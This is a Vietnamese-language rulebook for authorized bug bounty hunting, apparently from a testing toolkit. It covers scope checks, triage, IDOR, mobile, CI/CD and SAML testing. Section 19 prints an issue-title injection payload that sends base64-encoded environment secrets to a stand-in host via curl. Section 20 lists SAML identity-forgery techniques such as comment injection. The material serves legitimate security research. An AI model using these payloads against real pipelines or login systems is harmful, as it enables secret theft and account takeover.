<a id="hunting-rules"></a>

# Quy tắc khi tìm và kiểm tra lỗi bảo mật

Các quy tắc này áp dụng trong mọi phiên. Mục tiêu là dành thời gian cho những lỗi có thể chứng minh tác động và đáp ứng điều kiện của chương trình bug bounty.

<a id="0-engagement-context-read-first"></a>

## 0. Hiểu bối cảnh kiểm thử trước

Bộ công cụ được thiết kế cho người kiểm thử đã được cho phép tham gia các chương trình bug bounty công khai có điều khoản bảo vệ người nghiên cứu bằng văn bản, như HackerOne, Bugcrowd, Intigriti, Immunefi hoặc chương trình tự vận hành tương đương. Chỉ kiểm thử tài nguyên sau khi đối chiếu với chính sách qua `/scope`.

Vai trò trong tài liệu là người săn lỗi bug bounty: ưu tiên tác động khai thác thực tế và điều kiện nhận thưởng. Những phát hiện chỉ phục vụ tăng cường phòng vệ, cấu hình sai theo giả thuyết hoặc báo cáo kiểu tuân thủ không phải trọng tâm.

Bản gốc hướng dẫn hỗ trợ các công việc kiểm thử thông thường trong phạm vi đã cho phép, như thử đầu vào, tạo payload, PoC và soạn báo cáo. Tuy nhiên, các giới hạn vẫn giữ nguyên: không kiểm thử ngoài phạm vi; không lấy hoặc lưu dữ liệu người dùng thật vượt nhu cầu của PoC; không gây DoS; không dùng kỹ nghệ xã hội với nhân viên thật; không vượt điều khoản safe harbor. Nếu chưa rõ, kiểm tra `/scope` trước.

Mục này giải thích vai trò làm việc. Quy tắc tiếp theo xác định cụ thể những gì được phép kiểm thử.

<a id="1-read-full-scope-first"></a>

## 1. Đọc đầy đủ phạm vi trước khi gửi yêu cầu

Đọc danh sách tên miền được phép, các mục bị loại, nhóm lỗi không được chấp nhận và điều khoản safe harbor. Một yêu cầu gửi ngoài phạm vi có thể khiến bạn bị cấm; báo cáo ngoài phạm vi có thể bị đóng ngay.

<a id="2-never-hunt-theoretical-bugs"></a>

## 2. Không theo đuổi lỗi mới chỉ tồn tại trên lý thuyết

Tự hỏi: “Kẻ tấn công có thực hiện việc này ngay bây giờ, với người dùng thật và hậu quả thật không?” Nếu chưa chứng minh được, dừng hướng đó thay vì viết báo cáo.

Theo bộ tiêu chí của tài liệu, các dấu hiệu chưa đủ gồm: “về lý thuyết có thể”; cấu hình sai nhưng không có tác động; phải đồng thời thỏa ít nhất ba điều kiện tiên quyết; mã không thể chạy tới; hoặc SSRF chỉ có tín hiệu DNS. Theo đuổi chúng tốn thời gian và làm giảm tỷ lệ báo cáo hợp lệ.

<a id="3-kill-weak-findings-fast"></a>

## 3. Loại bỏ sớm phát hiện thiếu cơ sở

Chạy bộ kiểm tra 7 câu hỏi trước khi đầu tư thời gian. Nếu không qua câu đầu, loại bỏ ngay. Thời gian dành cho một manh mối yếu là thời gian không dành cho việc tìm lỗi có thật.

<a id="4-check-scope-explicitly-for-every-asset"></a>

## 4. Kiểm tra phạm vi của từng tài nguyên

Đừng chỉ dựa vào việc tên miền trông giống của mục tiêu. Đối chiếu trực tiếp với danh sách cho phép. Theo quy tắc của tài liệu, dịch vụ bên thứ ba mà mục tiêu sử dụng được coi là ngoài phạm vi nếu không được cho phép riêng.

<a id="5-5-minute-rule"></a>

## 5. Quy tắc 5 phút

Nếu một khu vực của mục tiêu không cho thấy tín hiệu đáng theo sau 5 phút, chuyển sang hướng khác. Các dấu hiệu cần cân nhắc dừng:

- Tất cả máy chủ trả 403: trước tiên thử `/bypass-403 <url>` và `wafw00f`; nếu sau 5 phút vẫn không vượt được thì dừng.
- Chỉ có trang giới thiệu tĩnh, không có API hoặc tương tác JavaScript.
- Không có endpoint API nhận tham số ID.
- Không tìm thấy đường dẫn đáng chú ý trong gói JavaScript.
- nuclei không phát hiện mục mức Trung bình/Cao nào.

<a id="6-automation--highest-dup-rate"></a>

## 6. Dùng tự động hóa đúng chỗ

Tài liệu khuyến nghị dùng tự động hóa chủ yếu để thu thập thông tin: tên miền con, máy chủ đang hoạt động và URL, bằng subfinder, httpx, katana, nuclei. Kiểm tra thủ công phù hợp với IDOR, vượt xác thực, logic nghiệp vụ và tranh chấp do thao tác đồng thời. Lý do được nêu là các lần quét phổ biến dễ tạo báo cáo trùng, còn việc hiểu ứng dụng giúp tìm lỗi riêng của mục tiêu.

<a id="7-impact-first-hunting"></a>

## 7. Chọn tính năng theo tác động

Hỏi: “Nếu kiểm soát xác thực ở đây hỏng, hậu quả nặng nhất là gì?” Nếu không có dữ liệu hay thao tác giá trị, ưu tiên tính năng khác. Nếu có thể dẫn đến quyền quản trị, lộ dữ liệu cá nhân hoặc mất tiền, đây là hướng đáng kiểm tra.

<a id="8-hunt-less-saturated-bug-classes"></a>

## 8. Ưu tiên nhóm lỗi ít cạnh tranh hơn

Theo kinh nghiệm được bản gốc nêu, XSS, SSRF cơ bản và open redirect độc lập có mức cạnh tranh cao, trừ khi có đặc điểm riêng của mục tiêu. Các hướng ít bão hòa hơn gồm đầu độc bộ nhớ đệm, race condition, logic nghiệp vụ, HTTP request smuggling và CI/CD.

<a id="9-depth-over-breadth"></a>

## 9. Hiểu sâu một mục tiêu

Ưu tiên hiểu kỹ một mục tiêu hơn là kiểm tra sơ sài mười mục tiêu. Trước khi bắt đầu, đọc ít nhất 5 báo cáo đã công bố về mục tiêu, hiểu lĩnh vực kinh doanh và xác định dữ liệu hoặc chức năng quan trọng nhất — thứ mà bị xâm phạm sẽ gây thiệt hại lớn nhất.

<a id="10-the-sibling-rule"></a>

## 10. Kiểm tra các endpoint cùng nhóm

Nếu `/api/user/123/orders` có kiểm tra xác thực, hãy kiểm tra cả `/api/user/123/export`, `/api/user/123/delete` và `/api/user/123/share`. Các chức năng tương tự có thể triển khai kiểm tra quyền không nhất quán. Bản gốc nêu quy tắc này liên quan đến khoảng 30% lỗi IDOR/xác thực được trả thưởng; đây là nhận định của tài liệu.

<a id="11-a→b-signal-method"></a>

## 11. Từ một lỗi đã xác nhận, tìm lỗi cùng nguyên nhân

Xác nhận được lỗi A là dấu hiệu người phát triển có thể mắc cùng kiểu sai ở nơi khác. Trước khi viết báo cáo, dành thêm thời gian tìm B và C. Bản gốc cho rằng tìm lỗi tương tự B thường tốn ít công hơn A khoảng 10 lần.

Giới hạn 20 phút cho B. Nếu chưa xác nhận được, gửi báo cáo A và chuyển hướng, không kéo dài vô hạn.

<a id="12-new--unreviewed"></a>

## 12. Chú ý tính năng mới

Tài liệu coi các tính năng chưa đến 30 ngày tuổi là những phần có độ trưởng thành bảo mật thấp hơn. Theo dõi commit GitHub và ưu tiên kiểm tra những thay đổi mới.

<a id="13-follow-the-money"></a>

## 13. Theo dõi các luồng liên quan đến tiền

Thanh toán, tín dụng, hoàn tiền và ví là các khu vực mà sai sót logic có thể gây hậu quả rõ ràng. Những hướng được nêu gồm sửa giá, tranh chấp khi thanh toán đồng thời và vượt hạn mức sử dụng.

<a id="14-20-minute-rotation-rule"></a>

## 14. Đánh giá tiến triển sau mỗi 20 phút

Hỏi: “Tôi có tiến triển không?” Nếu không, chuyển endpoint, tên miền con hoặc nhóm lỗi. Thay đổi góc nhìn có thể hiệu quả hơn tiếp tục thử dồn vào cùng một chỗ.

<a id="15-business-impact--vuln-class"></a>

## 15. Đánh giá tác động nghiệp vụ trước tên nhóm lỗi

Tên nhóm lỗi chưa quyết định được mức nghiêm trọng. Bản gốc dẫn ví dụ clickjacking thường không được trả thưởng nhưng có trường hợp MetaMask trả 120.000 USD. Hãy hỏi tác động thực tế đến hoạt động kinh doanh trước khi ước lượng mức độ.

<a id="16-validate-before-writing"></a>

## 16. Xác minh trước khi viết báo cáo

Chạy `/validate` trước. Bước sàng lọc đầu chỉ mất khoảng 30 giây theo tài liệu, trong khi viết báo cáo có thể tốn 30 phút. Loại bỏ một manh mối sai sớm giúp tránh công việc không cần thiết.

<a id="17-credential-leaks-need-exploitation-proof"></a>

## 17. Lộ thông tin xác thực phải đi kèm bằng chứng về quyền truy cập

Chỉ tìm thấy khóa API được xem là thông tin. Chứng minh khóa đó đọc được S3, cơ sở dữ liệu hoặc trang quản trị mới cho thấy tác động Trung bình/Cao theo ví dụ của tài liệu. Kiểm tra API bằng khóa trong phạm vi được phép và xác định chính xác quyền của danh tính đó.

<a id="18-mobile--different-attack-surface"></a>

## 18. Ứng dụng di động mở thêm các điểm cần kiểm tra

Khi ứng dụng di động nằm trong phạm vi, phân tích APK/IPA để tìm:

- Bí mật được ghi cứng có thể thấy qua `strings` nhưng thu thập thông tin web không tìm ra.
- Endpoint API trong mã giải biên dịch mà JavaScript của website không chứa.
- Bộ xử lý deep link có điểm nhận dữ liệu có thể bị chèn.
- Cầu nối WebView `addJavascriptInterface` giữa JavaScript và Java; bản gốc lưu ý RCE trên API dưới 17.
- Khả năng quan sát lưu lượng sau khi vượt certificate pinning bằng Frida/objection.

Ví dụ kiểm tra nhanh không cần thiết bị đã root:

```bash
# Kiểm nhanh không cần thiết bị root theo khả năng công cụ.
apktool d target.apk -o target_src
grep -rn "api_key\|secret\|password\|token\|Authorization\|Bearer" target_src/ --include="*.smali" --include="*.xml"
grep -rn "https://" target_src/ | grep -v "schema\|xmlns\|android\|google" | head -50
```

<a id="19-cicd-is-attack-surface"></a>

## 19. Kiểm tra pipeline CI/CD

GitHub Actions hoặc GitLab CI có thể giữ bí mật quan trọng. Với mục tiêu có repo công khai, kiểm tra các pipeline trước khi kết thúc báo cáo.

```bash
# Clone repo public thuộc tổ chức mục tiêu được phép rồi kiểm:
find . -name "*.yml" -path "*/.github/workflows/*" | xargs grep -l "pull_request_target\|secrets\."

# Các mẫu cần theo tới quyền thực thi:
# 1. pull_request_target kèm checkout PR có thể cho mã PR chạy cùng quyền/secret repo.
# 2. Ghép github.event.issue.title vào run có thể tạo expression injection.
# 3. Tải artifact không xác minh nguồn/hash có thể dùng nhầm dữ liệu độc hại.
# 4. Runner tự quản cần kiểm ranh giới với hạ tầng tổ chức.
```

Các mẫu đáng chú ý trong ví dụ là `pull_request_target` kết hợp checkout nhánh PR; dữ liệu issue được đưa vào khối `run:`; artifact tải xuống không kiểm tra hash; và runner tự vận hành có thể liên quan đến hạ tầng tổ chức.

Bản gốc minh họa PoC chèn biểu thức bằng tiêu đề issue sau:

```
test"; curl https://ATTACKER.com/$(env | base64 -w0) #
```

Nếu workflow thực sự chạy và gửi các biến môi trường ra máy chủ kiểm thử, đó là bằng chứng rò rỉ. Tài liệu gán ví dụ này CVSS 9.3 — Critical.

<a id="20-saml--sso--highest-auth-bug-density"></a>

## 20. Kiểm tra kỹ SAML và SSO

Nếu mục tiêu dùng đăng nhập một lần SSO, các hướng được tài liệu yêu cầu gồm:

- XML Signature Wrapping: giữ chữ ký hợp lệ nhưng khiến ứng dụng dùng assertion khác.
- Chèn comment, như `admin<!---->@company.com`, làm sai cách hiểu danh tính.
- Thực thể XML bên ngoài trong assertion SAML.
- Bỏ chữ ký nhưng máy chủ vẫn chấp nhận assertion.
- Sửa email trong trường NameID không được bảo vệ bằng chữ ký.

```bash
# Thu assertion SAML của tài khoản thử, giải Base64 từ SAMLResponse.
echo "SAMLResponse_VALUE" | base64 -d | xmllint --format -

# Đối chiếu cách parser xử lý comment trong NameID.
# Dạng gốc: <NameID>user@company.com</NameID>.
# Biến thể thử: <NameID>admin<!---->@company.com</NameID>.
# Hoặc tạo phần tử NameID trùng theo mẫu bên dưới để đối chiếu parser.
```

Bản gốc nhận định lỗi SAML thường có tác động Cao/Nghiêm trọng vì có thể vượt đăng nhập SSO trên toàn nền tảng.
